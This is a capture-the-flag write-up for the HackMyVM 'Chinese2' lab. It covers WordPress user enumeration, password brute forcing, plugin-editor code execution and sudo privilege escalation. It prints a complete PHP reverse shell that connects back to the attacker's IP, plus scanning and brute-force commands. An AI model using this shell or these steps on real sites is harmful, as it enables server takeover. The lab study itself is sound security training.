---
title: "HackMyVM - Chinese2 Writeup"
date: 2026-12-21T15:25:41+05:30
description: "HackMyVM Chinese2 writeup covering WordPress user enumeration, weak credentials, plugin editor RCE, and unrestricted sudo privilege escalation."
summary: "Enumerated a WordPress user and cracked the weak password to gain administrator access. Modified the Hello Dolly plugin to obtain a www-data reverse shell, used a password hint to switch to user a, then abused unrestricted sudo privileges to gain root access."
platform: "hackmyvm"
difficulty: "easy"
os: "Linux"
status: "active"
featured: true
featured_image: "/images/writeups/hackmyvm/Chinese2.png"
tags: ["linux", "nmap", "wordpress", "wpscan", "user-enumeration", "weak-credentials", "password-bruteforce", "wordpress-admin", "plugin-editor", "php", "remote-code-execution", "reverse-shell", "www-data", "credential-disclosure", "privilege-escalation", "sudo", "root"]
skills: ["Network Discovery", "Nmap", "WhatWeb", "Gobuster", "WordPress Enumeration", "WPScan", "Password Cracking", "WordPress Plugin Exploitation", "PHP Reverse Shell", "Linux User Enumeration", "Credential Discovery", "Linux Privilege Escalation", "Sudo Misconfiguration Exploitation"]
comments: false
draft: false
---

## Overview

<img width="680" height="429" alt="Chinese2" src="/images/writeups/hackmyvm/Chinese2.png" />

Chinese2 is an easy Linux machine featuring a vulnerable WordPress installation with weak credentials and excessive administrator privileges. WordPress user enumeration reveals the account `123456`, whose weak password provides administrator access. Editing the Hello Dolly plugin leads to remote code execution and a reverse shell as `www-data`. A password hint reveals the local user's weak password, allowing access to user `a`, who has unrestricted sudo privileges and can escalate to root.

The attack chain moves from WordPress user enumeration → weak credentials → WordPress administrator access → plugin editor RCE → www-data → weak local password → user a → unrestricted sudo → root.

### Key Vulnerabilities

- WordPress REST API user enumeration exposes the username `123456`.
- Weak WordPress credentials (`123456:123456`) allow administrator access.
- Administrator access to the Hello Dolly plugin editor enables PHP code execution and a reverse shell.
- A password hint reveals the weak local password for user `a`.
- User `a` has unrestricted `(ALL : ALL) ALL` sudo privileges, allowing complete root access.


## 🖧 Network Discovery

First, scan the local network to identify active hosts using `arp-scan`.

```bash
sudo arp-scan --localnet
```

**Discovered hosts:**

```text
$ sudo arp-scan  --localnet
[sudo] password for arc: 
Interface: eth0, type: EN10MB, MAC: 00:0c:29:8d:a8:e2, IPv4: 192.168.29.56
WARNING: Cannot open MAC/Vendor file ieee-oui.txt: Permission denied
WARNING: Cannot open MAC/Vendor file mac-vendor.txt: Permission denied
Starting arp-scan 1.10.0 with 256 hosts (https://github.com/royhills/arp-scan)
192.168.29.1    ac:10:07:a3:0a:57       (Unknown)
192.168.29.67   da:66:f6:a0:42:e1       (Unknown: locally administered)
192.168.29.82   ce:7a:ba:e4:c2:a0       (Unknown: locally administered)
192.168.29.196  08:00:27:50:2e:38       (Unknown)

4 packets received by filter, 0 packets dropped by kernel
Ending arp-scan 1.10.0: 256 hosts scanned in 2.009 seconds (127.43 hosts/sec). 4 responded  
```

The target machine was identified as:`192.168.29.196`

## 🔎 Enumeration

### Port Scanning

Run a full TCP port scan with service and version detection.

```bash
nmap -n -Pn -sVC -p- --min-rate 5000 192.168.29.196
```

**Nmap Results:**

```text
$ nmap -n -Pn -sVC -p- --min-rate 5000 192.168.29.196
Starting Nmap 7.99 ( https://nmap.org ) at 2026-12-19 01:27 -0800
Nmap scan report for 192.168.29.196
Host is up (0.0042s latency).
Not shown: 65534 closed tcp ports (reset)
PORT   STATE SERVICE VERSION
80/tcp open  http    Apache httpd 2.4.7 ((Ubuntu))
|_http-title: Chinese2 &#8211; Just another WordPress site
| http-robots.txt: 1 disallowed entry 
|_/wp-admin/
|_http-server-header: Apache/2.4.7 (Ubuntu)
|_http-generator: WordPress 4.9.18
MAC Address: 08:00:27:50:2E:38 (Oracle VirtualBox virtual NIC)

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 20.90 seconds
```

The scan also identifies WordPress 4.9.18 from the website's metadata.

| Port | Service | Version / Details |
|:---|:---|:---|
| 80 | HTTP | Apache 2.4.7 (Ubuntu) |
| — | CMS | WordPress 4.9.18 |

### Web Technology Enumeration

Use WhatWeb to identify the technologies running on the website.

```bash
whatweb http://192.168.29.196/
```

**Interesting results:**

```text
$ whatweb http://192.168.29.196/                                                                
http://192.168.29.196/ [200 OK] Apache[2.4.7], 
Country[RESERVED][ZZ], 
HTML5, 
HTTPServer[Ubuntu Linux][Apache/2.4.7 (Ubuntu)], 
IP[192.168.29.196], JQuery[1.12.4], 
MetaGenerator[WordPress 4.9.18], 
PHP[5.5.9-1ubuntu4.29], 
PoweredBy[WordPress,WordPress,], 
Script[text/javascript], 
Title[Chinese2 &#8211; 
Just another WordPress site], 
UncommonHeaders[link], 
WordPress[4.9.18], 
X-Powered-By[PHP/5.5.9-1ubuntu4.29] 
```

The website is running WordPress `4.9.18` with PHP `5.5.9` on an Ubuntu Apache server.

### Configure Local Hostname

Add the target IP to the local hosts file.

```bash
echo '192.168.29.196 chinese2' | sudo tee -a /etc/hosts
```

The website can now be accessed using:`http://chinese2/`

<img width="1918" height="932" alt="Screenshot_2026-12-19_01_30_15" src="https://github.com/user-attachments/assets/75f000cd-931e-40b9-ab62-56e4b8fb18f6" />

The homepage displays the default WordPress site titled `Chinese2`.

### Directory Enumeration

Use `Gobuster` to enumerate common web directories and files.

```bash
gobuster dir -u http://192.168.29.196/ \
-w /usr/share/wordlists/SecLists/Discovery/Web-Content/common.txt
```

**Interesting results:**

```text
$ gobuster dir -u http://192.168.29.196/ -w /usr/share/wordlists/SecLists/Discovery/Web-Content/common.txt 
===============================================================
Gobuster v3.8.2
by OJ Reeves (@TheColonial) & Christian Mehlmauer (@firefart)
===============================================================
[+] Url:                     http://192.168.29.196/
[+] Method:                  GET
[+] Threads:                 10
[+] Wordlist:                /usr/share/wordlists/SecLists/Discovery/Web-Content/common.txt
[+] Negative Status codes:   404
[+] User Agent:              gobuster/3.8.2
[+] Timeout:                 10s
===============================================================
Starting gobuster in directory enumeration mode
===============================================================
.htaccess            (Status: 403) [Size: 290]
.htpasswd            (Status: 403) [Size: 290]
.hta                 (Status: 403) [Size: 285]
0                    (Status: 301) [Size: 0] [--> http://192.168.29.196/0/]
admin                (Status: 302) [Size: 0] [--> http://chinese2/wp-admin/]
atom                 (Status: 301) [Size: 0] [--> http://192.168.29.196/feed/atom/]
dashboard            (Status: 302) [Size: 0] [--> http://chinese2/wp-admin/]
embed                (Status: 301) [Size: 0] [--> http://192.168.29.196/embed/]
favicon.ico          (Status: 200) [Size: 0]
feed                 (Status: 301) [Size: 0] [--> http://192.168.29.196/feed/]
index.php            (Status: 301) [Size: 0] [--> http://192.168.29.196/]
login                (Status: 302) [Size: 0] [--> http://chinese2/wp-login.php]
page1                (Status: 301) [Size: 0] [--> http://192.168.29.196/]
rdf                  (Status: 301) [Size: 0] [--> http://192.168.29.196/feed/rdf/]
render?url=https://www.google.com (Status: 301) [Size: 0] [--> http://192.168.29.196/render%3Furl=https:/www.google.com]
render/https://www.google.com (Status: 301) [Size: 0] [--> http://192.168.29.196/render/https:/www.google.com]
robots.txt           (Status: 200) [Size: 67]
rss                  (Status: 301) [Size: 0] [--> http://192.168.29.196/feed/]
rss2                 (Status: 301) [Size: 0] [--> http://192.168.29.196/feed/]
server-status        (Status: 403) [Size: 294]
wp-admin             (Status: 301) [Size: 318] [--> http://192.168.29.196/wp-admin/]
wp-content           (Status: 301) [Size: 320] [--> http://192.168.29.196/wp-content/]
wp-includes          (Status: 301) [Size: 321] [--> http://192.168.29.196/wp-includes/]
xmlrpc.php           (Status: 405) [Size: 42]
Progress: 4751 / 4751 (100.00%)
===============================================================
Finished
===============================================================
```

Most of the discovered WordPress-related paths redirect to the `/wp-admin/` login or administration interface.


## 🅆 WordPress User Enumeration

Since the website is running WordPress, use `WPScan` to enumerate users.

```bash
wpscan --url http://192.168.29.196/ --enumerate u
```

**Interesting results:**

```text
$ wpscan --url http://192.168.29.196/ --enumerate u            
_______________________________________________________________
         __          _______   _____
         \ \        / /  __ \ / ____|
          \ \  /\  / /| |__) | (___   ___  __ _ _ __ Â®
           \ \/  \/ / |  ___/ \___ \ / __|/ _` | '_ \
            \  /\  /  | |     ____) | (__| (_| | | | |
             \/  \/   |_|    |_____/ \___|\__,_|_| |_|

                  WordPress Security Scanner
                         Version 4.1.0
                    An Automattic endeavor
                    https://automattic.com
_______________________________________________________________

[+] URL: http://192.168.29.196/ [192.168.29.196]
[+] Started: Sat Dec 19 01:44:01 2026
[+] Command Line: wpscan --url http://192.168.29.196/ --enumerate u
[+] Hostname: arc

Interesting Finding(s):

[+] Headers
 | Interesting Entries:
 |  - Server: Apache/2.4.7 (Ubuntu)
 |  - X-Powered-By: PHP/5.5.9-1ubuntu4.29
 | Found By: Headers (Passive Detection)
 | Confidence: 100%

[+] robots.txt found: http://192.168.29.196/robots.txt
 | Interesting Entries:
 |  - /wp-admin/
 |  - /wp-admin/admin-ajax.php
 | Found By: Robots Txt (Aggressive Detection)
 | Confidence: 100%

[+] XML-RPC seems to be enabled: http://192.168.29.196/xmlrpc.php
 | Found By: Direct Access (Aggressive Detection)
 | Confidence: 100%
 | References:
 |  - http://codex.wordpress.org/XML-RPC_Pingback_API
 |  - https://www.rapid7.com/db/modules/auxiliary/scanner/http/wordpress_ghost_scanner/
 |  - https://www.rapid7.com/db/modules/auxiliary/dos/http/wordpress_xmlrpc_dos/
 |  - https://www.rapid7.com/db/modules/auxiliary/scanner/http/wordpress_xmlrpc_login/
 |  - https://www.rapid7.com/db/modules/auxiliary/scanner/http/wordpress_pingback_access/

[+] WordPress readme found: http://192.168.29.196/readme.html
 | Found By: Direct Access (Aggressive Detection)
 | Confidence: 100%

[+] Upload directory has listing enabled: http://192.168.29.196/wp-content/uploads/
 | Found By: Direct Access (Aggressive Detection)
 | Confidence: 100%

[+] The external WP-Cron seems to be enabled: http://192.168.29.196/wp-cron.php
 | Found By: Direct Access (Aggressive Detection)
 | Confidence: 60%
 | References:
 |  - https://www.iplocation.net/defend-wordpress-from-ddos
 |  - https://github.com/wpscanteam/wpscan/issues/1299

[+] WordPress version 4.9.18 identified (Insecure, released on 2021-05-12).
 | Found By: Emoji Settings (Passive Detection)
 |  - http://192.168.29.196/, Match: '-release.min.js?ver=4.9.18'
 | Confirmed By: Meta Generator (Passive Detection)
 |  - http://192.168.29.196/, Match: 'WordPress 4.9.18'

[i] The main theme could not be detected.

[+] Enumerating Users (via Passive and Aggressive Methods)

[+] 123456
 | Found By: Wp Json Api (Aggressive Detection)
 |  - http://192.168.29.196/wp-json/wp/v2/users/?per_page=100&page=1
 Brute Forcing Author IDs - Time: 00:00:00 <===============================================================================> (10 / 10) 100.00% Time: 00:00:00
[i] 1 user(s) Identified.
[!] No WPScan API Token given, as a result vulnerability data has not been output.
[!] You can get a free API token with 25 daily requests by registering at https://wpscan.com/register
[+] Finished: Sat Dec 19 01:44:03 2026
[+] Requests Done: 21
[+] Cached Requests: 31
[+] Most response codes received: 404: 13, 200: 8
[+] Data Sent: 5.426 KB
[+] Data Received: 270.965 KB
[+] Memory used: 152.301 MB
[+] Elapsed time: 00:00:02
```

WPScan successfully identifies a user named:

```
123456
```

### Password Brute Force

Next, attempt to discover the user's password using WPScan and the `Rockyou.txt` wordlist.

```bash
wpscan --url http://chinese2/ \
--usernames 123456 \
--passwords /usr/share/wordlists/rockyou.txt
```

**Successful result:**

```text
$ wpscan --url http://chinese2/ --usernames 123456  --passwords /usr/share/wordlists/rockyou.txt
_______________________________________________________________
         __          _______   _____
         \ \        / /  __ \ / ____|
          \ \  /\  / /| |__) | (___   ___  __ _ _ __ Â®
           \ \/  \/ / |  ___/ \___ \ / __|/ _` | '_ \
            \  /\  /  | |     ____) | (__| (_| | | | |
             \/  \/   |_|    |_____/ \___|\__,_|_| |_|

                  WordPress Security Scanner
                         Version 4.1.0
                    An Automattic endeavor
                    https://automattic.com
_______________________________________________________________

[+] URL: http://chinese2/ [192.168.29.98]
[+] Started: Sat Dec 19 03:12:07 2026
[+] Command Line: wpscan --url http://chinese2/ --usernames 123456 --passwords /usr/share/wordlists/rockyou.txt
[+] Hostname: arc
........
........
[+] Performing password attack on Xmlrpc against 1 user/s
[SUCCESS] - 123456 / 123456                                                                                                                                  
Trying 123456 / password Time: 00:00:00 <====================================================================================> (5 / 5) 100.00% Time: 00:00:00

[!] Valid Combinations Found:
 | Username: 123456, Password: 123456

[!] No WPScan API Token given, as a result vulnerability data has not been output.
[!] You can get a free API token with 25 daily requests by registering at https://wpscan.com/register
[+] Finished: Sat Dec 19 03:12:16 2026
[+] Requests Done: 40
[+] Cached Requests: 7
[+] Most response codes received: 200: 25, 404: 12, 500: 2, 302: 1
[+] Data Sent: 11.918 KB
[+] Data Received: 318.346 KB
[+] Memory used: 206.141 MB
[+] Elapsed time: 00:00:08
```

We have successfully discovered the user's credentials.

<badge color="success">Credentials Found</badge>

| Username | Password |
|:---|:---|
| `123456` | `123456` |

## 🔌🐚 Initial Access – WordPress Plugin Editor RCE

Navigate to the WordPress login page: `http://chinese2/wp-login.php`

<img width="1918" height="885" alt="Screenshot_2026-12-19_03_19_00" src="https://github.com/user-attachments/assets/1934f5f3-3ca4-4b4a-bc13-d8504be4dd3d" />

Log in using the discovered credentials.

<img width="1918" height="887" alt="Screenshot_2026-12-19_03_19_17" src="https://github.com/user-attachments/assets/1023bc70-7cba-4092-a372-4f2d2d120235" />

The account provides Administrator access to the WordPress dashboard.

### Activate Hello Dolly Plugin

From the WordPress dashboard:

<img width="1918" height="859" alt="Screenshot_2026-12-19_03_28_54" src="https://github.com/user-attachments/assets/0c36460e-4c48-4746-84fd-aadc28a4ebfc" />

1. Navigate to **Plugins**.
2. Locate the **Hello Dolly** plugin.
3. Activate the plugin.
4. Navigate to **Plugins → Plugin File Editor**.

<img width="1918" height="861" alt="Screenshot_2026-12-19_03_33_01" src="https://github.com/user-attachments/assets/6d04bcf2-5c3b-4775-b558-71ae5b129804" />

5. Select `Hello Dolly` from the plugin dropdown.
6. Open the `hello.php` file.

Replace the existing PHP code with a reverse shell payload.

### PHP Reverse Shell

Use the Pentest Monkey PHP reverse shell and configure the attacker IP and listening port.

```php
<?php
set_time_limit (0);
$VERSION = "1.0";
$ip = '192.168.29.56';
$port = 443;
$chunk_size = 1400;
$write_a = null;
$error_a = null;
$shell = 'uname -a; w; id; sh -i';
$daemon = 0;
$debug = 0;
if (function_exists('pcntl_fork')) {
     $pid = pcntl_fork();
     
     if ($pid == -1) {
          printit("ERROR: Can't fork");
          exit(1);
     }     
     if ($pid) {
          exit(0);  // Parent exits
     }
     if (posix_setsid() == -1) {
          printit("Error: Can't setsid()");
          exit(1);
     }
     $daemon = 1;
} else {
     printit("WARNING: Failed to daemonise.  This is quite common and not fatal.");
}
chdir("/");
umask(0);
// Open reverse connection
$sock = fsockopen($ip, $port, $errno, $errstr, 30);
if (!$sock) {
     printit("$errstr ($errno)");
     exit(1);
}
$descriptorspec = array(
   0 => array("pipe", "r"),  // stdin is a pipe that the child will read from
   1 => array("pipe", "w"),  // stdout is a pipe that the child will write to
   2 => array("pipe", "w")   // stderr is a pipe that the child will write to
);
$process = proc_open($shell, $descriptorspec, $pipes);
if (!is_resource($process)) {
     printit("ERROR: Can't spawn shell");
     exit(1);
}
stream_set_blocking($pipes[0], 0);
stream_set_blocking($pipes[1], 0);
stream_set_blocking($pipes[2], 0);
stream_set_blocking($sock, 0);
printit("Successfully opened reverse shell to $ip:$port");
while (1) {
     if (feof($sock)) {
          printit("ERROR: Shell connection terminated");
          break;
     }
     if (feof($pipes[1])) {
          printit("ERROR: Shell process terminated");
          break;
     }
     $read_a = array($sock, $pipes[1], $pipes[2]);
     $num_changed_sockets = stream_select($read_a, $write_a, $error_a, null);
     if (in_array($sock, $read_a)) {
          if ($debug) printit("SOCK READ");
          $input = fread($sock, $chunk_size);
          if ($debug) printit("SOCK: $input");
          fwrite($pipes[0], $input);
     }
     if (in_array($pipes[1], $read_a)) {
          if ($debug) printit("STDOUT READ");
          $input = fread($pipes[1], $chunk_size);
          if ($debug) printit("STDOUT: $input");
          fwrite($sock, $input);
     }
     if (in_array($pipes[2], $read_a)) {
          if ($debug) printit("STDERR READ");
          $input = fread($pipes[2], $chunk_size);
          if ($debug) printit("STDERR: $input");
          fwrite($sock, $input);
     }
}
fclose($sock);
fclose($pipes[0]);
fclose($pipes[1]);
fclose($pipes[2]);
proc_close($process);
function printit ($string) {
     if (!$daemon) {
          print "$string\n";
     }
}
?>
```

<img width="1752" height="1001" alt="Screenshot_2026-12-19_03_42_32" src="https://github.com/user-attachments/assets/7d3c4169-4913-4869-91d0-884cc70b6623" />

Save the changes by clicking `Update File`.

### Catch the Reverse Shell

Start a listener on port `443`.

```bash
penelope -p 443
```

After updating the plugin, trigger the modified PHP code.

**Listener Output:**

```text
$ penelope -p 443 
[+] Listening for reverse shells on 0.0.0.0:443 -> 127.0.0.1 • 192.168.29.56
➤  🏠 Main Menu (m) 💀 Payloads (p) 🔄 Clear (Ctrl-L) 🚫 Quit (q/Ctrl-C)
[+] [New Reverse Shell] => chinese2 192.168.29.136 Linux-x86_64 👤 www-data(33) 😍️ Session ID <1>
[+] ⭐ Agent deployed via /usr/bin/python3
[+] Interacting with session [1] • PTY • Menu key F12 ⇐
[+] Session log: /home/arc/.penelope/sessions/chinese2~192.168.29.136-Linux-x86_64/2026_12_19-03_42_46-348-www-data(33).log
───────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────
[+] [New Reverse Shell] => chinese2 192.168.29.136 Linux-x86_64 👤 www-data(33) 😍️ Session ID <2>
www-data@chinese2:/$ id ; whoami ; hostname
uid=33(www-data) gid=33(www-data) groups=33(www-data)
www-data
chinese2
www-data@chinese2:/$ 
```

We have successfully obtained a reverse shell as `www-data`.

## ⬆️ Privilege Escalation – www-data to User a

Enumerate the local users to identify possible privilege escalation targets.

```bash
cat /etc/passwd | grep bash
```

**Output:**

```text
www-data@chinese2:/$ cat /etc/passwd | grep bash
root:x:0:0:root:/root:/bin/bash
a:x:1000:1000:a,,,:/home/a:/bin/bash
www-data@chinese2:/$ 
```

The system contains a regular user named `a` other than `root`.

### Discover the Password Hint

While enumerating files, inspect the user flag file.

```bash
cat /var/www/html/user.txt | grep -i hint
```

**Output:**

```text
www-data@chinese2:/$ cat /var/www/html/user.txt | grep -i hint
Hint: The key is the first lowercase letter, both for name and secret.
```

The hint indicates that the username and password are both based on the first lowercase letter.

Since the discovered account is `a`, try the password `a`.

### Switch to User a

```bash
su a
```

Enter the password: `a`

```text
www-data@chinese2:/$ su a
Password: 
a@chinese2:/$ id ; whoami ;hostname
uid=1000(a) gid=1000(a) ç»„=1000(a),4(adm),24(cdrom),27(sudo),30(dip),46(plugdev),108(lpadmin),124(sambashare)
a
chinese2
a@chinese2:/$ 
```

We have successfully escalated from `www-data` to user `a`.

## 👑 Privilege Escalation – User a to Root

Now check the sudo permissions available to user `a`.

```bash
sudo -l
```

**Output:**

```text
a@chinese2:/$ sudo -l
[sudo] password for a: 
åŒ¹é… %2$s ä¸Š %1$s çš„é»˜è®¤æ¡ç›®ï¼š
    env_reset, mail_badpass, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin

ç”¨æˆ· a å¯ä»¥åœ¨ chinese2 ä¸Šè¿è¡Œä»¥ä¸‹å‘½ä»¤ï¼š
    (ALL : ALL) ALL
a@chinese2:/$ 
```

This means user `a` can execute any command as any user through sudo.

### Obtain Root Shell

Execute:

```bash
sudo su
```

Verify root access:

```text
a@chinese2:/$ sudo su
root@chinese2:/# id ; whoami ; hostname
uid=0(root) gid=0(root) ç»„=0(root)
root
chinese2
root@chinese2:/# 
```

We have successfully escalated to root.

## 🏁 Flags

### User Flag

```bash
cat /var/www/html/user.txt
```

```text
root@chinese2:/# cat /var/www/html/user.txt 
flag{Great job, you've reached the user stage! *** ******** ** ****.}
```

### Root Flag

```bash
cat /root/root.txt
```

```text
root@chinese2:/# cat /root/root.txt 
flag{Congratulations, you **** ****** **** ****}
```



## 🚀Key Takeaways

- WordPress user enumeration can expose usernames through public REST API endpoints.
- Weak passwords can allow attackers to compromise privileged WordPress accounts.
- Administrator access to the plugin editor can lead to server-side code execution.
- Password hints and weak local credentials can enable lateral privilege escalation.
- Unrestricted sudo permissions provide complete root access.
- Restricting plugin editing, enforcing strong passwords, and auditing sudo permissions are essential security measures.


**Learn → Break → Defend → Repeat**